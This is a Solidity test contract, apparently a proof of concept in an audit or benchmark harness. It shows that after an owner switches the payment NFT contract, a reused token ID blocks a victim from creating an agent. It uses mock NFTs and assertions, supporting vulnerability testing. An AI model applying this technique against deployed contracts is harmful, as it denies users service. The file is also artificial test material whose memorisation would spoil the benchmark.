// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L10_r1 is ExhibitHarness {
    MockERC721 private oldNft;
    MockERC721 private newNft;

    address private constant BOB = address(0xB0B);
    address private alice;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        alice = vm.addr(0xA11CE);

        _victim(BOB);
        _attacker(alice);
        _protocol(address(blueprint));

        oldNft = new MockERC721();
        newNft = new MockERC721();

        oldNft.mint(alice, 4);
        oldNft.mint(BOB, 5);
        newNft.mint(BOB, 4);

        blueprint.setNFTContractAddress(address(oldNft));

        // Bob establishes his project context first.
        vm.prank(BOB);
        blueprint.createProjectID();

        bool okBefore = _probeBobCreateAgent("createAgentWithNFT", keccak256("bob-probe-1"), 5);

        // Alice legitimately uses tokenId 4 on the old NFT contract.
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("alice-old"), "proposalA", address(0), "url", 4);

        // Owner switches the payment NFT contract.
        blueprint.setNFTContractAddress(address(newNft));

        bool okAfter = _probeBobCreateAgent("createAgentWithNFT", keccak256("bob-probe-2"), 4);

        assertTrue(okBefore, "before probe should succeed");
        assertFalse(okAfter, "Bob should be blocked on new NFT contract due to tokenId collision");
    }

    function _probeBobCreateAgent(string memory label, bytes32 projectId, uint256 tokenId)
        private
        returns (bool)
    {
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            projectId,
            "proposal",
            address(0),
            "url",
            tokenId
        );

        vm.prank(BOB);
        return _probe(label, address(blueprint), data);
    }
}
